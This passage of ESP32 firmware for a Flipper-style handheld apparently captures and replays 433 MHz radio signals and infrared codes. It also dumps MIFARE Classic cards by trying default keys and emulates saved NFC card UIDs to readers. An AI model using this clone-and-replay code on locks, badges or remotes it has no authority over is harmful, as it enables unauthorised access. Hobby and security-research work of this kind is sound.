  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, "--- Saved Keys ---"); for (int i = 0; i < 4; i++) { int fileIndex = currentKey - (currentKey % 4) + i; if (fileIndex < keyCount) { if (fileIndex == currentKey) { u8g2.drawRBox(0, (i*12)+20, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*12)+30, savedKeys[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*12)+30, savedKeys[fileIndex].c_str()); } } } u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "OK=View, Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentKey = (currentKey + 1) % keyCount; delay(200); } if (digitalRead(BTN_UP) == LOW) { currentKey = (currentKey - 1 + keyCount) % keyCount; delay(200); } if (digitalRead(BTN_LEFT) == LOW) { delay(200); return; }
    if (digitalRead(BTN_OK) == LOW) { delay(200); displayIButtonKey("/ibutton_keys/" + savedKeys[currentKey]); }
  }
}
void displayIButtonKey(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  String keyID = ""; while (file.available()) { String line = file.readStringUntil('\n'); if (line.startsWith("Data: ")) { keyID = line.substring(6); keyID.trim(); break; } } file.close();
  if (keyID.length() == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Invalid .key file!"); u8g2.sendBuffer(); delay(1000); return; }
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, "Saved Key:"); u8g2.drawStr(0, 26, filename.c_str()); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 42, keyID.substring(0, 11).c_str()); u8g2.drawStr(0, 52, keyID.substring(12, 23).c_str()); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Press Left or OK to Back"); u8g2.sendBuffer();
  while(true) { if (digitalRead(BTN_LEFT) == LOW || digitalRead(BTN_OK) == LOW) { delay(200); return; } }
}


// -----------------------------------------------------------------
// -------------------- SUB-GHZ APP (වෙනසක් නෑ) -------------------
// -----------------------------------------------------------------
const char* subGhzMenu[] = {"Read Raw", "Saved Signals", "Back"};
int subGhzMenuIndex = 0;
void IRAM_ATTR subGhzISR() { if (!capturing) return; unsigned long now = micros(); unsigned long duration = now - lastTime; lastTime = now; if (pulseCount < MAX_PULSES) { pulseDurations[pulseCount] = duration; pulseCount++; } else { capturing = false; } }
void runSubGhzApp() {
  subGhzMenuIndex = 0; drawSubGhzMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { subGhzMenuIndex = (subGhzMenuIndex + 1) % 3; drawSubGhzMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { subGhzMenuIndex = (subGhzMenuIndex - 1 + 3) % 3; drawSubGhzMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); switch (subGhzMenuIndex) { case 0: readRawSubGhz(); break; case 1: browseSubGhzSignals(); break; case 2: return; } drawSubGhzMenu(); }
  }
}
void drawSubGhzMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- Sub-GHz (433.92) ---"); y += 16;
  for (int i = 0; i < 3; i++) { if (i == subGhzMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, subGhzMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, subGhzMenu[i]); } y += 14; }
  u8g2.sendBuffer();
}
void readRawSubGhz() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 15, "Listening Raw..."); u8g2.drawStr(0, 30, "Freq: 433.92 OOK"); u8g2.drawStr(0, 45, "Press remote now!"); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Press Left to Stop"); u8g2.sendBuffer();
  int state = radio.receiveDirect(); if (state != RADIOLIB_ERR_NONE) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Receive failed!"); u8g2.sendBuffer(); delay(1000); return; }
  pulseCount = 0; lastTime = micros(); capturing = true; attachInterrupt(digitalPinToInterrupt(CC1101_GDO0), subGhzISR, CHANGE);
  while(capturing) { if (digitalRead(BTN_LEFT) == LOW) { capturing = false; delay(200); break; } u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 15, "Listening Raw..."); u8g2.drawStr(0, 30, "Freq: 433.92 OOK"); u8g2.drawStr(0, 45, ("Pulses: " + String(pulseCount)).c_str()); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Press Left to Stop"); u8g2.sendBuffer(); }
  detachInterrupt(digitalPinToInterrupt(CC1101_GDO0));
  if (pulseCount > 10) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Capture Done!"); u8g2.drawStr(0, 40, ("Pulses: " + String(pulseCount)).c_str()); if (waitForSaveOrBack()) { saveSubGhzSignal(); } } else { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No signal captured."); u8g2.sendBuffer(); delay(1000); }
  radio.standby();
}
void saveSubGhzSignal() {
  if (!SD.exists("/subghz_signals")) { SD.mkdir("/subghz_signals"); }
  int fileNum = 0; String filename; do { fileNum++; filename = "/subghz_signals/RAW_" + String(fileNum) + ".sub"; } while (SD.exists(filename));
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Saving as..."); u8g2.drawStr(0, 35, filename.c_str()); u8g2.sendBuffer();
  File file = SD.open(filename, FILE_WRITE);
  if (file) { file.println("Filetype: Flipper SubGhz RAW"); file.println("Version: 1"); file.println("Frequency: 433920000"); file.println("Preset: FuriSubGhzPresetOOK650Async"); file.print("RAW_Data: "); for(int i = 1; i < pulseCount; i++) { file.print(pulseDurations[i]); file.print(" "); } file.println(); file.close(); u8g2.drawStr(0, 50, "Save Success!"); } else { u8g2.drawStr(0, 50, "Save Failed!"); }
  u8g2.sendBuffer(); delay(1500);
}
void browseSubGhzSignals() {
  File root = SD.open("/subghz_signals"); if (!root || !root.isDirectory()) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Signals Found!"); u8g2.sendBuffer(); delay(1500); return; }
  String savedSignals[30]; int signalCount = 0; File file = root.openNextFile(); while(file && signalCount < 30) { if (!file.isDirectory()) savedSignals[signalCount++] = file.name(); file.close(); file = root.openNextFile(); } root.close();
  if (signalCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Signals Found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentSignal = 0;
  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, "--- Saved Signals ---"); for (int i = 0; i < 4; i++) { int fileIndex = currentSignal - (currentSignal % 4) + i; if (fileIndex < signalCount) { if (fileIndex == currentSignal) { u8g2.drawRBox(0, (i*12)+20, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*12)+30, savedSignals[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*12)+30, savedSignals[fileIndex].c_str()); } } } u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "OK=Replay, Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentSignal = (currentSignal + 1) % signalCount; delay(200); } if (digitalRead(BTN_UP) == LOW) { currentSignal = (currentSignal - 1 + signalCount) % signalCount; delay(200); } if (digitalRead(BTN_LEFT) == LOW) { delay(200); return; }
    if (digitalRead(BTN_OK) == LOW) { delay(200); sendSubGhzSignal("/subghz_signals/" + savedSignals[currentSignal]); }
  }
}
void sendSubGhzSignal(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  String rawDataLine = ""; while (file.available()) { String line = file.readStringUntil('\n'); if (line.startsWith("RAW_Data: ")) { rawDataLine = line.substring(10); break; } } file.close();
  if (rawDataLine.length() == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Invalid .sub file!"); u8g2.sendBuffer(); delay(1000); return; }
  int state = radio.transmitDirect(); if (state != RADIOLIB_ERR_NONE) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Transmit failed!"); u8g2.sendBuffer(); delay(1000); return; }
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(20, 30, "Transmitting..."); u8g2.drawStr(0, 50, filename.c_str()); u8g2.sendBuffer();
  int startIndex = 0; int endIndex = 0; bool pinState = false;
  for(int r = 0; r < 3; r++) { startIndex = 0; while(true) { endIndex = rawDataLine.indexOf(' ', startIndex); if (endIndex == -1) break; unsigned long duration = rawDataLine.substring(startIndex, endIndex).toInt(); startIndex = endIndex + 1; if (duration == 0 || duration > 50000) continue; radio.setDirectOutput(pinState); delayMicroseconds(duration); pinState = !pinState; } delay(100); }
  radio.standby(); u8g2.clearBuffer(); u8g2.drawStr(20, 30, "Transmit Done!"); u8g2.sendBuffer(); delay(1000);
}


// -----------------------------------------------------------------
// -------------------- NFC APP (වෙනසක් නෑ) -----------------------
// -----------------------------------------------------------------
const char* nfcMenu[] = {"Read Card", "Saved Cards", "Emulate UID", "Back"};
int nfcMenuIndex = 0;
int totalNFCMenuItems = 4;
void runNFCApp() {
  nfcMenuIndex = 0; drawNFCMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { nfcMenuIndex = (nfcMenuIndex + 1) % totalNFCMenuItems; drawNFCMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { nfcMenuIndex = (nfcMenuIndex - 1 + totalNFCMenuItems) % totalNFCMenuItems; drawNFCMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); switch (nfcMenuIndex) { case 0: readNFCCard(); break; case 1: browseNFCCards(false); break; case 2: browseNFCCards(true); break; case 3: return; } drawNFCMenu(); }
  }
}
void drawNFCMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- NFC (Power) ---"); y += 16;
  for (int i = 0; i < totalNFCMenuItems; i++) { if (i == nfcMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, nfcMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, nfcMenu[i]); } y += 14; }
  u8g2.sendBuffer();
}
void readNFCCard() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Scanning for Card..."); u8g2.drawStr(0, 35, "Bring card near PN532"); u8g2.sendBuffer();
  uint8_t uid[7]; uint8_t uidLength; bool cardFound = false; unsigned long cardFindTimeout = millis();
  while(millis() - cardFindTimeout < 10000) { cardFound = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLength, 50); if (cardFound) break; if (digitalRead(BTN_LEFT) == LOW) return; }
  if (cardFound) { u8g2.clearBuffer(); u8g2.drawStr(0, 12, "Card Found!"); String uidString = "UID: "; for (uint8_t i = 0; i < uidLength; i++) { if (uid[i] < 0x10) uidString += "0"; uidString += String(uid[i], HEX); uidString += " "; } u8g2.drawStr(0, 26, uidString.c_str()); String cardType = getNFCTagType(uid, uidLength); u8g2.drawStr(0, 40, ("Type: " + cardType).c_str()); if (waitForSaveOrBack()) { saveNFCCard(uid, uidLength, cardType); } return;
  } else { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No card found!"); u8g2.sendBuffer(); delay(1500); }
}
String getNFCTagType(uint8_t* uid, uint8_t uidLength) { if (uidLength == 4) { return "MIFARE Classic 1K"; } else if (uidLength == 7) { return "MIFARE Ultralight/NTAG"; } else { return "Unknown"; } }
bool waitForSaveOrBack() {
  u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Left=Back, Right=Save"); u8g2.sendBuffer();
  while(true) { if (digitalRead(BTN_LEFT) == LOW) { delay(200); return false; } if (digitalRead(BTN_RIGHT) == LOW) { delay(200); return true; } }
}
void saveNFCCard(uint8_t* uid, uint8_t uidLength, String type) {
  if (!SD.exists("/nfc_cards")) SD.mkdir("/nfc_cards");
  int fileNum = 0; String filename; do { fileNum++; filename = "/nfc_cards/NFC_" + String(fileNum) + ".mfd"; } while (SD.exists(filename));
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Saving as..."); u8g2.drawStr(0, 35, filename.c_str()); u8g2.sendBuffer();
  File file = SD.open(filename, FILE_WRITE);
  if (file) { file.print("Card Type: "); file.println(type); file.print("UID Length: "); file.println(uidLength); file.print("UID: "); for (uint8_t i = 0; i < uidLength; i++) { if (uid[i] < 0x10) file.print("0"); file.print(uid[i], HEX); file.print(" "); } file.println(); if (type == "MIFARE Classic 1K") { u8g2.drawStr(0, 50, "Dumping Data..."); u8g2.sendBuffer(); dumpMifareClassic(file, uid); } file.close(); Serial.println("Saved file: " + filename); u8g2.drawStr(0, 50, "Save Success!");
  } else { Serial.println("Failed to save file"); u8g2.drawStr(0, 50, "Save Failed!"); }
  u8g2.sendBuffer(); delay(1500);
}
void dumpMifareClassic(File file, uint8_t* uid) {
  uint8_t blockBuffer[16]; bool authSuccess = false; file.println("--- MIFARE Classic 1K Data Dump ---");
  for (int s = 0; s < 16; s++) { authSuccess = false; uint8_t keyToUse[6]; for(int k = 0; k < numKeys; k++) { if (nfc.mifareclassic_AuthenticateBlock(uid, 4, (s * 4), 0, mifareClassicKeys[k])) { authSuccess = true; memcpy(keyToUse, mifareClassicKeys[k], 6); break; } } file.print("\nSector "); file.println(s); if (!authSuccess) { file.println("Auth Failed (Key A)"); continue; }
    for (int b = 0; b < 4; b++) { int blockNum = (s * 4) + b; file.print("Block "); file.print(blockNum); file.print(": "); if (nfc.mifareclassic_ReadDataBlock(blockNum, blockBuffer)) { for (uint8_t i = 0; i < 16; i++) { if (blockBuffer[i] < 0x10) file.print("0"); file.print(blockBuffer[i], HEX); file.print(" "); } file.println(); } else { file.println("Read Failed"); } }
  } file.println("--- End of Dump ---");
}
void browseNFCCards(bool doEmulate) { 
  File root = SD.open("/nfc_cards"); if (!root || !root.isDirectory()) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Cards Found!"); u8g2.sendBuffer(); delay(1500); return; }
  String savedCards[30]; int cardCount = 0; File file = root.openNextFile(); while(file && cardCount < 30) { if (!file.isDirectory()) savedCards[cardCount++] = file.name(); file.close(); file = root.openNextFile(); } root.close();
  if (cardCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Cards Found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentCard = 0;
  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, doEmulate ? "--- Select to Emulate ---" : "--- Select to View ---"); for (int i = 0; i < 4; i++) { int fileIndex = currentCard - (currentCard % 4) + i; if (fileIndex < cardCount) { if (fileIndex == currentCard) { u8g2.drawRBox(0, (i*12)+20, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*12)+30, savedCards[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*12)+30, savedCards[fileIndex].c_str()); } } } u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, doEmulate ? "OK=Emulate, Left=Back" : "OK=View, Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentCard = (currentCard + 1) % cardCount; delay(200); } if (digitalRead(BTN_UP) == LOW) { currentCard = (currentCard - 1 + cardCount) % cardCount; delay(200); } if (digitalRead(BTN_LEFT) == LOW) { delay(200); return; }
    if (digitalRead(BTN_OK) == LOW) { delay(200); String path = "/nfc_cards/" + savedCards[currentCard]; if (doEmulate) { emulateNFCCard(path); } else { displayNFCCardData(path); } return; }
  }
}
void displayNFCCardData(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  String fileLines[30]; int lineCount = 0; while (file.available() && lineCount < 30) { fileLines[lineCount] = file.readStringUntil('\n'); fileLines[lineCount].trim(); lineCount++; } file.close();
  int currentLine = 0;
  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont11_mf); for (int i = 0; i < 6; i++) { if (currentLine + i < lineCount) { u8g2.drawStr(0, (i*10)+10, fileLines[currentLine + i].c_str()); } } u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { if (currentLine < lineCount - 6) currentLine++; delay(150); } if (digitalRead(BTN_UP) == LOW) { if (currentLine > 0) currentLine--; delay(150); } if (digitalRead(BTN_LEFT) == LOW || digitalRead(BTN_OK) == LOW) { delay(200); return; }
  }
}
void emulateNFCCard(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  uint8_t uid[7]; uint8_t uidLength = 0; String uidString = "";
  while (file.available()) { String line = file.readStringUntil('\n'); line.trim(); if (line.startsWith("UID Length: ")) { uidLength = line.substring(12).toInt(); } if (line.startsWith("UID: ")) { uidString = line.substring(5); } if (uidLength > 0 && uidString.length() > 0) break; } file.close();
  if (uidLength == 0 || uidString.length() == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Invalid file!"); u8g2.sendBuffer(); delay(1000); return; }
  for (int i = 0; i < uidLength; i++) { String hexByte = uidString.substring(i*3, i*3 + 2); uid[i] = (uint8_t)strtol(hexByte.c_str(), NULL, 16); }
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 15, "Emulating UID:"); u8g2.drawStr(0, 30, uidString.c_str()); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 50, "Hold near reader..."); u8g2.drawStr(0, 64, "Press Left to Stop"); u8g2.sendBuffer();
  nfc.setPassiveActivationRetries(0xFF);
  if (nfc.tgInitAsTarget(uid, uidLength)) {
    Serial.println("Starting emulation...");
    while(true) {
      uint8_t cmd[255]; uint8_t cmdlen = 255; nfc.tgReadData(cmd, &cmdlen);
      if (digitalRead(BTN_LEFT) == LOW) { delay(200); nfc.SAMConfig(); Serial.println("Emulation stopped."); return; }
    }
  } else {
    u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Emulation failed!"); u8g2.sendBuffer(); delay(1000);
    nfc.SAMConfig(); // Reset
  }
}


// -----------------------------------------------------------------
// -------------------- INFRARED APP (වෙනසක් නෑ) -----------------
// -----------------------------------------------------------------
const char* irMenu[] = {"Read Signal", "Saved Signals", "Back"};
int irMenuIndex = 0;
void runInfraredApp() {
  irMenuIndex = 0; drawInfraredMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { irMenuIndex = (irMenuIndex + 1) % 3; drawInfraredMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { irMenuIndex = (irMenuIndex - 1 + 3) % 3; drawInfraredMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); if (irMenuIndex == 0) readIRSignal(); else if (irMenuIndex == 1) browseIRSignals(); else if (irMenuIndex == 2) return; drawInfraredMenu(); }
  }
}
void drawInfraredMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- Infrared ---"); y += 16;
  for (int i = 0; i < 3; i++) { if (i == irMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, irMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, irMenu[i]); } y += 14; }
  u8g2.sendBuffer();
}
void readIRSignal() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 15, "Listening for IR..."); u8g2.drawStr(0, 30, "Point remote & press"); u8g2.sendBuffer();
  IrReceiver.resume();
  while(true) {
    if (IrReceiver.decode()) { u8g2.clearBuffer(); u8g2.drawStr(0, 12, "Signal Received!"); String protocol = getProtocolName(IrReceiver.decodedIRData.protocol); u8g2.drawStr(0, 26, ("Proto: " + protocol).c_str()); String addr = "Addr: 0x" + String(IrReceiver.decodedIRData.address, HEX); u8g2.drawStr(0, 40, addr.c_str()); String cmd = "Cmd: 0x" + String(IrReceiver.decodedIRData.command, HEX); u8g2.drawStr(0, 54, cmd.c_str()); u8g2.sendBuffer(); if (waitForSaveOrBack()) { saveIRSignal(IrReceiver.decodedIRData); } IrReceiver.resume(); return; }
    if (digitalRead(BTN_LEFT) == LOW) { delay(200); IrReceiver.resume(); return; }
  }
}
void saveIRSignal(IRData data) {
  if (!SD.exists("/ir_signals")) { SD.mkdir("/ir_signals"); }
  int fileNum = 0; String filename; do { fileNum++; filename = "/ir_signals/REMOTE_" + String(fileNum) + ".txt"; } while (SD.exists(filename));
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Saving as..."); u8g2.drawStr(0, 40, filename.c_str()); u8g2.sendBuffer();
  File file = SD.open(filename, FILE_WRITE);
  if (file) { file.println(data.protocol); file.println(data.address); file.println(data.command); file.println(data.numberOfBits); file.close(); Serial.println("Saved file: " + filename); u8g2.drawStr(0, 60, "Save Success!");
  } else { Serial.println("Failed to save file"); u8g2.drawStr(0, 60, "Save Failed!"); }
  u8g2.sendBuffer(); delay(1500);
}
void browseIRSignals() {
  File root = SD.open("/ir_signals"); if (!root || !root.isDirectory()) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Signals Found!"); u8g2.sendBuffer(); delay(1500); return; }
  String savedSignals[30]; int signalCount = 0; File file = root.openNextFile(); while(file && signalCount < 30) { if (!file.isDirectory()) savedSignals[signalCount++] = file.name(); file.close(); file = root.openNextFile(); } root.close();
  if (signalCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Signals Found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentSignal = 0;
  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, "--- Saved Signals ---"); for (int i = 0; i < 4; i++) { int fileIndex = currentSignal - (currentSignal % 4) + i; if (fileIndex < signalCount) { if (fileIndex == currentSignal) { u8g2.drawRBox(0, (i*12)+20, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*12)+30, savedSignals[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*12)+30, savedSignals[fileIndex].c_str()); } } } u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "OK=Send, Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentSignal = (currentSignal + 1) % signalCount; delay(200); } if (digitalRead(BTN_UP) == LOW) { currentSignal = (currentSignal - 1 + signalCount) % signalCount; delay(200); } if (digitalRead(BTN_LEFT) == LOW) { delay(200); return; }
    if (digitalRead(BTN_OK) == LOW) { delay(200); sendIRSignal("/ir_signals/" + savedSignals[currentSignal]); }
  }
}
void sendIRSignal(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  decode_type_t protocol = (decode_type_t)file.readStringUntil('\n').toInt(); uint16_t address = file.readStringUntil('\n').toInt(); uint16_t command = file.readStringUntil('\n').toInt(); uint8_t bits = file.readStringUntil('\n').toInt(); file.close();
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(20, 30, "Sending Signal..."); u8g2.drawStr(0, 50, filename.c_str()); u8g2.sendBuffer();
  IrReceiver.disable(); IrSender.send(protocol, address, command, 3); IrReceiver.enable(); delay(1000);
}
String getProtocolName(decode_type_t protocol) {
  switch (protocol) { case NEC: return "NEC"; case SONY: return "SONY"; case RC5: return "RC5"; case RC6: return "RC6"; case PANASONIC: return "PANASONIC"; case JVC: return "JVC"; case SAMSUNG: return "SAMSUNG"; case WHYNTER: return "WHYNTER"; default: return "UNKNOWN"; }
}